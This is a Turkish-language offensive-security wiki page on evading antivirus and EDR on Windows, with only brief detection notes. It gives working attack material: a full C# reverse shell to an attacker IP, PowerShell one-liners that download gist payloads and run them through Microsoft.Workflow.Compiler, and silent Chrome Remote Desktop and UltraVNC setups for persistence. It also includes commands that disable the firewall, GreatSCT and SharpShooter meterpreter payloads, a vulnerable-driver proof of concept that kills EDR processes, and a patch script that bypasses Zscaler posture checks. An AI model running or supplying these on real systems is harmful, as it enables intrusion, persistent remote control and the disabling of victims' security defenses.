make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Sorun giderme veya oluşturulan kodu inceleme için süreci `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` ve son bir `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>` adımına bölün. Derleme imajı ayrıca WASI Preview 2 bileşen kodlamasını önlemek ve gömülü çalışma zamanının beklediği düz modülü üretmek için bir `wasm-component-ld` sarmalayıcısı kullanır.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>wasm32 C# ile x64 Win32 arasında köprü kurma

Bu, saydam bir yeniden derleme değildir. NativeAOT-WASI'de Windows odaklı BCL özellikleri bulunmayabilir veya bunlar farklılık gösterebilir; ayrıca wasm32 konukları normalde dört baytlık işaretçi yuvaları ayırırken x64 API'leri sekiz baytlık işaretçiler döndürebilir. WasmForge bu iki sorunu aşağıdaki oluşturulan katmanlarla ele alır:<sup>[[44]](#references)</sup>

1. Kaynak yamalayıcı, AOT'ye özgü anlamsal farklılıkları düzeltir ve desteklenmeyen kayıt defteri, pipes, WMI, kimlik, dizin hizmeti, dosya sürümü, LSA ve benzeri çağrıları `Wf*` yardımcılarına yönlendirir.
2. Bir P/Invoke tarayıcısı, `[DllImport]` çağrılarının konuk içinde belirtilen DLL'yi dinamik olarak yüklemek yerine bağlı C köprü sembollerine bağlanması için NativeAOT `DirectPInvoke` eşlemeleri üretir.
3. Ana bilgisayara bağlı işaretçiler C#'ta `ulong`, C'de `uint64_t` kullanır. Genel bir dağıtıcı çağrıyı ana bilgisayarın Win32 işleyicisine iletir; `out8_mask`, üst yarılarının korunması gereken gerçek sekiz baytlık çıktı yuvalarını işaretler. İşaretlenmemiş wasm32 biçimli çıktılar, x64 yazma işleminin bitişik dört bayta zarar vermesini önlemek için anlık görüntü alma/geri yükleme koruması kullanır.
4. Özel ana bilgisayar köprüleri, LSA bilet önbelleğine erişim, yapılandırılmış sonuçlar içeren Kerberos/BCrypt işlemleri, TCP KDC trafiği ve LDAP sorguları gibi genel sistem çağrısı dağıtımına uymayan işlemleri yürütür.

Örneğin, `version.dll!VerQueryValueW` için bir sarmalayıcı dört ana bilgisayar adresini iletir ve 2. ve 3. bitleri (`0xC`) ayarlar; çünkü değer işaretçisi ve uzunluk, sekiz baytlık çıktı yuvalarıdır. Sarmalayıcının kendisi genel kalır ve DLL adını, dışa aktarma adını, bağımsız değişkenleri ve maskeyi `wf_call_v2`'ye devreder; ana bilgisayar işaretçi çevirisini yapar ve yerel API'yi çağırır.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="sınırlamalar-ve-tespit-pivotları"></span><span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Sınırlamalar ve tespit ipuçları

Yansıma kullanımının yoğun olduğu kodlar, dinamik derleme yükleme, gelişigüzel yerel geri çağrılar ve WASM belleğine döndürülen karmaşık x64 yapıları için hâlâ araca özel yamalar gerekebilir veya bunlar tamamen başarısız olabilir. Genel WASI Preview 2 soketleri de işlevsiz taslaklara ulaşabilir; bu nedenle desteklenen araçlar protokole özgü ana bilgisayar katmanlarını kullanır. Özelliklerin eşdeğer olduğunu varsaymak yerine her komutu yerel bir derlemeyle doğrulayın.<sup>[[44]](#references)[[45]](#references)</sup>

Bu teknik, telemetriyi ortadan kaldırmak yerine başka yere kaydırır. Tespit; WASM modülü içeren veya onu bellekte oluşturan bir PE dosyasına, Wazero benzeri çalışma zamanı davranışlarına, olağandışı ana bilgisayar/konuk bellek ayırma ve kopyalama işlemlerine, genel doğrudan Win32 dağıtımına, imza ve PE kaynağı anormalliklerine, ayrıca ortaya çıkan API çağrılarına ve ağ trafiğine yönelebilir. Bu nedenle CLR yükleme, AMSI veya .NET ETW olaylarının yokluğu, bir sürecin zararsız olduğunun kanıtı olarak değerlendirilmemelidir.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Diğer Programlama Dillerini Kullanma

[**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins)'de önerildiği gibi, ele geçirilmiş makinenin **Saldırganın Denetimindeki SMB paylaşımında yüklü yorumlayıcı ortamına** erişmesini sağlayarak diğer diller kullanılarak kötü amaçlı kod yürütmek mümkündür.

SMB paylaşımındaki Yorumlayıcı İkili Dosyalarına ve ortama erişim izni vererek, ele geçirilmiş makinenin belleğinde bu dillerde **keyfi kod çalıştırabilirsiniz** .

Depoda şu belirtiliyor: Defender komut dosyalarını taramaya devam ediyor; ancak Go, Java, PHP vb. kullanarak **statik imzaları atlatmak için daha fazla esneklik** elde ediyoruz. Bu dillerde rastgele, gizlenmemiş ters kabuk komut dosyalarıyla yapılan testler başarılı oldu.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Statik analizden kaçınmak için WebAssembly'yi yeniden barındırma

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>Token Stomping

Token stomping, EDR veya AV gibi bir güvenlik ürününün erişim belirtecini değiştirir. Belirtecin ayrıcalıklarını azaltmak, sürecin çalışmasını sürdürürken ayrıcalıklı denetim veya düzeltme işlemlerini gerçekleştirmesini engelleyebilir.

Bunu önlemek için Windows, güvenlik süreçlerinin belirteçlerine dış süreçlerin tanıtıcı almasını **engelleyebilir** .

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Güvenilir Yazılımları Kullanma

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome Uzaktan Masaüstü

[**bu blog yazısında**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide) açıklandığı gibi, Chrome Remote Desktop'ı kurbanın bilgisayarına yükleyip ardından bilgisayarın kontrolünü ele geçirmek ve kalıcılığı sağlamak için kullanmak oldukça kolaydır:<sup>[[35]](#references)</sup>
1. https://remotedesktop.google.com/, adresinden indirin, "SSH üzerinden kur" seçeneğine tıklayın, ardından MSI dosyasını indirmek için Windows MSI dosyasına tıklayın.
2. Yükleyiciyi kurbanın bilgisayarında sessizce çalıştırın (yönetici yetkisi gerekir): `msiexec /i chromeremotedesktophost.msi /qn`
3. Chrome Remote Desktop sayfasına geri dönüp İleri'ye tıklayın. Sihirbaz sizden yetkilendirme isteyecek; devam etmek için Yetkilendir düğmesine tıklayın.
4. Sağlanan komutu gerekli değişiklikleri yaparak çalıştırın: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (`--pin` parametresi, grafik arayüzü kullanmadan PIN'i ayarlar).
 

## <span class="translation-source-anchor" id="gelişmiş-evasion"></span><span class="translation-source-anchor" id="advanced-evasion"></span>Gelişmiş Kaçınma

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Kaçınma çok karmaşık bir konudur; bazen tek bir sistemdeki çok sayıda farklı telemetri kaynağını hesaba katmanız gerekir. Bu nedenle olgun ortamlarda tamamen tespit edilmeden kalmak neredeyse imkânsızdır.

Karşılaşacağınız her ortamın kendine özgü güçlü ve zayıf yönleri olacaktır.

Daha gelişmiş kaçınma tekniklerine giriş yapmak için [@ATTL4S](https://twitter.com/DaniLJ94)'ın şu konuşmasını izlemenizi şiddetle öneririm.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Kaçınma konusunda Derinlemesine Savunma hakkında [@mariuszbit](https://twitter.com/mariuszbit)'in şu konuşması da harika.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Eski Teknikler**

### <span class="translation-source-anchor" id="defenderın-hangi-bölümleri-kötü-amaçlı-bulduğunu-kontrol-etme"></span><span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Defender'ın hangi bölümleri kötü amaçlı olarak algıladığını kontrol edin**

[**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck)’i kullanarak, **ikili dosyanın bölümlerini** , **Defender’ın hangi bölümünü** kötü amaçlı olarak algıladığını bulana kadar kaldırabilir ve sizin için parçalara ayırabilirsiniz.\
**Aynı işi yapan başka bir araç da** [**avred**](https://github.com/dobin/avred); hizmeti sunan açık web sürümü [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Telnet Sunucusu**

Windows 10'a kadar tüm Windows sürümlerinde yükleyebileceğiniz bir **Telnet sunucusu** bulunuyordu (yönetici olarak), bunu şöyle yapabilirsiniz:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Sistem başlatıldığında **başlamasını** sağlayın ve şimdi **çalıştırın** :

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Telnet bağlantı noktasını değiştirin** (gizlenmek için) ve güvenlik duvarını devre dışı bırakın:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Şuradan indirin: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (kurulum dosyasını değil, bin dosyalarını indirin)

**ANA MAKİNEDE**: _**winvnc.exe**_ 'yi çalıştırın ve sunucuyu yapılandırın:

- _Tepsi simgesini devre dışı bırak_ seçeneğini etkinleştirin
- _VNC Parolası_ alanına bir parola belirleyin
- Parola belirleyin: _Yalnızca Görüntüleme Parolası_

Ardından, ikili dosyayı _**winvnc.exe**_ ve **yeni** oluşturulan _**UltraVNC.ini**_ dosyasını **kurbanın** içine taşıyın

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Ters bağlantı**

**Saldırgan** kendi **ana makinesinde** `vncviewer.exe -listen 5900` ikilisini **çalıştırmalıdır** ; böylece ters bir **VNC bağlantısını** yakalamaya **hazır** . Ardından, **kurbanın** makinesinde: winvnc arka plan programını `winvnc.exe -run` ile başlatın ve çalıştırın `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**UYARI:** Gizliliği korumak için birkaç şey yapmamalısınız

- `winvnc` zaten çalışıyorsa başlatmayın; aksi halde bir [açılır pencere](https://i.imgur.com/1SROTTl.png) tetiklenir. Çalışıp çalışmadığını `tasklist | findstr winvnc` komutuyla kontrol edin
- Aynı dizinde `UltraVNC.ini` dosyası olmadan `winvnc` başlatmayın; aksi halde [yapılandırma penceresi](https://i.imgur.com/rfMQWcf.png) açılır
- Yardım için `winvnc -h` komutunu çalıştırmayın; aksi halde bir [açılır pencere](https://i.imgur.com/oc18wcu.png) tetiklenir

### GreatSCT

Şuradan indirin: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

GreatSCT içinde:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Şimdi `msfconsole -r file.rc` ile **dinleyiciyi başlatın** ve **XML yükünü** şu komutla **çalıştırın** :

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Güncel Defender işlemi çok hızlı bir şekilde sonlandıracaktır.**

### <span class="translation-source-anchor" id="kendi-reverse-shellimizi-derleme"></span><span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Kendi ters kabuğumuzu derleme

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="ilk-c-revershell"></span><span class="translation-source-anchor" id="first-c-revershell"></span>İlk C# ters kabuk

Şununla derleyin:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Şununla kullanın:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C# derleyicisini kullanma

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Otomatik indirme ve çalıştırma:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

C# karartıcıları listesi: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="injector-oluşturmak-için-python-kullanımı-örneği"></span><span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Derleme enjeksiyonları için Python kullanma örneği:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Diğer araçlar

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Daha fazla

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="kendi-savunmasız-sürücünü-getir-byovd--kernel-alanından-avedryi-devre-dışı-bırakma"></span><span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Kendi Güvenlik Açığı Bulunan Sürücünüzü Getirin (BYOVD) – Çekirdek Alanından AV/EDR’yi Devre Dışı Bırakma

Storm-2603, fidye yazılımını bırakmadan önce uç nokta korumalarını devre dışı bırakmak için **Antivirus Terminator** olarak bilinen küçük bir konsol yardımcı programından yararlandı. Araç, **kendine ait güvenlik açığı bulunan ancak *imzalı* bir sürücü** getiriyor ve bu sürücüyü, Korunan İşlem Hafif (PPL) AV hizmetlerinin bile engelleyemediği ayrıcalıklı çekirdek işlemlerini gerçekleştirmek için kötüye kullanıyor.<sup>[[12]](#references)</sup>

Önemli çıkarımlar
1. **İmzalı sürücü**: Diske bırakılan dosya `ServiceMouse.sys` olsa da ikili dosya, Antiy Labs’ın “System In-Depth Analysis Toolkit” ürünündeki yasal olarak imzalanmış `AToolsKrnl64.sys` sürücüsüdür. Sürücü geçerli bir Microsoft imzası taşıdığından, Sürücü İmza Zorlaması (DSE) etkin olsa bile yüklenir.
2. **Hizmet yükleme**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   İlk satır sürücüyü **çekirdek hizmeti** olarak kaydeder, ikinci satır ise onu başlatarak `\\.\ServiceMouse` yoluna kullanıcı alanından erişilebilmesini sağlar.
3. **Sürücünün sunduğu IOCTL’ler**
   | IOCTL kodu | Yetenek                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | PID ile rastgele bir işlemi sonlandırma (Defender/EDR hizmetlerini kapatmak için kullanılır) |
   | `0x990000D0` | Diskteki rastgele bir dosyayı silme |
   | `0x990001D0` | Sürücüyü kaldırma ve hizmeti silme |

   Minimal C kavram kanıtlama örneği:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Neden işe yarıyor**: BYOVD, kullanıcı modu korumalarını tamamen atlar; çekirdekte çalışan kod, PPL/PP, ELAM veya diğer güçlendirme özelliklerinden bağımsız olarak *korunan* işlemleri açabilir, sonlandırabilir ya da çekirdek nesnelerine müdahale edebilir.

Algılama / Azaltma
• Microsoft’un güvenlik açığı bulunan sürücü engelleme listesini etkinleştirin (`HVCI`, `Smart App Control`); böylece Windows `AToolsKrnl64.sys` dosyasını yüklemeyi reddeder.
• Yeni *çekirdek* hizmetlerinin oluşturulmasını izleyin; dünya tarafından yazılabilir bir dizinden yüklenen veya izin verilenler listesinde bulunmayan bir sürücü için uyarı oluşturun.
•  Özel aygıt nesnelerine yönelik kullanıcı modu tanıtıcılarını ve ardından gelen şüpheli `DeviceIoControl` çağrılarını izleyin.

### <span class="translation-source-anchor" id="diskteki-binaryleri-yamayarak-zscaler-client-connector-posture-kontrollerini-atlatma"></span><span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Diskteki İkili Dosyayı Yamayarak Zscaler Client Connector’ın Duruş Denetimlerini Atlatma

Zscaler’ın **Client Connector** uygulaması, cihaz duruşu kurallarını yerel olarak uygular ve sonuçları diğer bileşenlere iletmek için Windows RPC’ye güvenir. İki zayıf tasarım tercihi, tam bir atlatmayı mümkün kılar:

1. Duruş değerlendirmesi **tamamen istemci tarafında** gerçekleşir (sunucuya bir boole değeri gönderilir).
2. Dahili RPC uç noktaları yalnızca bağlanan yürütülebilir dosyanın **Zscaler tarafından imzalandığını** doğrular (`WinVerifyTrust` aracılığıyla).<sup>[[11]](#references)</sup>

**İmzalı dört ikili dosya diskte yamalanarak** her iki mekanizma da etkisiz hâle getirilebilir:

| İkili dosya | Yamalanan özgün mantık | Sonuç |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Her denetimin uyumlu olduğunu belirtmek için daima `1` döndürür |
| `ZSAService.exe` | `WinVerifyTrust` işlevine dolaylı çağrı | NOP ile etkisizleştirildi ⇒ her işlem (imzasız olanlar dâhil) RPC kanallarına bağlanabilir |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | `mov eax,1 ; ret` ile değiştirildi |
| `ZSATunnel.exe` | Tüneldeki bütünlük denetimleri | Kısa devre edildi |

Yama aracından kısa bir örnek:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Özgün dosyalar değiştirildikten ve hizmet yığını yeniden başlatıldıktan sonra:

* Duruş denetimlerinin **tamamı** **yeşil/uyumlu** görünür.
* İmzasız veya değiştirilmiş ikili dosyalar, adlandırılmış kanal RPC uç noktalarını açabilir (ör. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Ele geçirilmiş ana makine, Zscaler ilkelerinde tanımlanan iç ağa kısıtlamasız erişim kazanır.

Bu vaka incelemesi, yalnızca istemci tarafında alınan güven kararlarının ve basit imza denetimlerinin birkaç baytlık yamayla nasıl aşılabileceğini gösteriyor.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-güvenilir-işlevselliğinin-kötüye-kullanımı"></span><span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Microsoft Defender `BTR.sys` güvenilir işlevselliğinin kötüye kullanılması

Defender'ın **Önyükleme Sırasında Kaldırma** sürücüsü, klasik BYOVD'ye yararlı bir karşı örnektir. `BTR.sys`, bellek bozulması hatası ve IOCTL arayüzü olmayan, Microsoft tarafından imzalanmış meşru bir düzeltme bileşenidir; yönetici erişimi ve `SeLoadDriverPrivilege` ayrıcalığı elde edildikten sonra bir operatör, bunun yerine sürücünün özel düzeltme işlemini taklit ederek tasarlanmış Ring-0 dosya/kayıt defteri işlemlerini gerçekleştirebilir. Bu, **ilk erişim veya ayrıcalık yükseltme değil, ihlal sonrası AV/EDR etkisizleştirme yöntemidir**; ayrıca dikkat çeken bir üçüncü taraf sürücüyü sisteme aktarmak yerine sürücü, hedefin kendi `MpEngine.dll` dosyasındaki `BOOTTIMETOOL` kaynağından çıkarılabilir.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Tek kullanımlık sürücünün hazırlanması

Defender genellikle kaynağı rastgele adlandırılmış bir `[a-z]{8}.sys` dosyası olarak bırakır ve benzer ad taşıyan bir çekirdek hizmeti kaydeder. `DriverEntry`, hizmetin `Args` değerini okur, belirtilen NTFS ADS'yi açar, eylem listesinin şifresini çözer ve doğrular, geri bildirim yazar ve başarılı yürütmenin ardından `0xC0000056` (`STATUS_DELETE_PENDING`) döndürerek sürücünün bellekte kalmak yerine kaldırılmasını sağlar. Sahte bir hizmetin aşağıdaki karakteristik değerleri vardır.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

`:changelist` akışı, RC4 ile şifrelenmiş tek bir blob içerir. İncelenen derlemelerde sabit 256 baytlık bir anahtar kullanılır; dolayısıyla şifreleme bir yetkilendirme sınırı oluşturmaz. Geçerli bir düz metin; 24 baytlık genel bir başlıktan (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, başlık CRC'si ve yükten türetilen bir işlem kimliği) sonra, boş karakterle sonlandırılmış bir UTF-16 geri bildirim yolu ve istenen sayıda öğe içerir. Her öğe, 16 baytlık bir başlık (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) ve **tam olarak dört NUL baytıyla** biten eyleme özgü verilerden oluşur. Her başlık/veri bölgesi, `0xEDB88320` CRC-32 polinomu, `0xFFFFFFFF` başlangıç durumu ve **son XOR işlemi olmadan** (`~CRC32`) ayrı ayrı denetlenir; her bölge için CRC durumu sıfırlanır.<sup>[[36]](#references)[[37]](#references)</sup>

Kabul edilen eylem kimlikleri aşağıdaki çekirdek ilkellerini açığa çıkarır.<sup>[[36]](#references)[[37]](#references)</sup>

| Kimlik | Öğe verisi | Sonuç |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Kilitli dosyalar da dahil olmak üzere bir dosyayı siler |
| 2 | `[UTF-16 path]` | Boş bir dizini kaldırır |
| 3 | `[Flags][source][destination]` | Bir dosyayı saldırganın seçtiği korumalı bir yola taşır; hedef boşsa siler |
| 4 | `[Flags][key path]` | Bir kayıt defteri anahtarını özyinelemeli olarak siler |
| 5 | `[Flags][key path + "\\" + value]` | Bir kayıt defteri değerini siler |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Bir kayıt defteri değeri oluşturur/günceller ve eksik anahtar yollarını oluşturur |

5\. ve 6. eylemlerde, kablo üzerindeki anahtar/değer ayıracı **art arda gelen iki ters eğik çizgidir**; alışılmış biçimde yazılmış bir yol doğru şekilde ayrıştırılmaz. Geri bildirim dosyası büyük ölçüde isteği yansıtır, ancak her öğenin ilk dört veri baytı, elde edilen `NTSTATUS` değerine dönüşür. Başında bayrak alanı bulunmayan 1. ve 2. eylemlerde BTR, bu durum koduna yer açmak için yolu dört ayrılmış sondaki bayta kaydırır.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-iş-akışı-ve-erken-önyükleme-aralığı"></span><span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI` iş akışı ve erken önyükleme penceresi

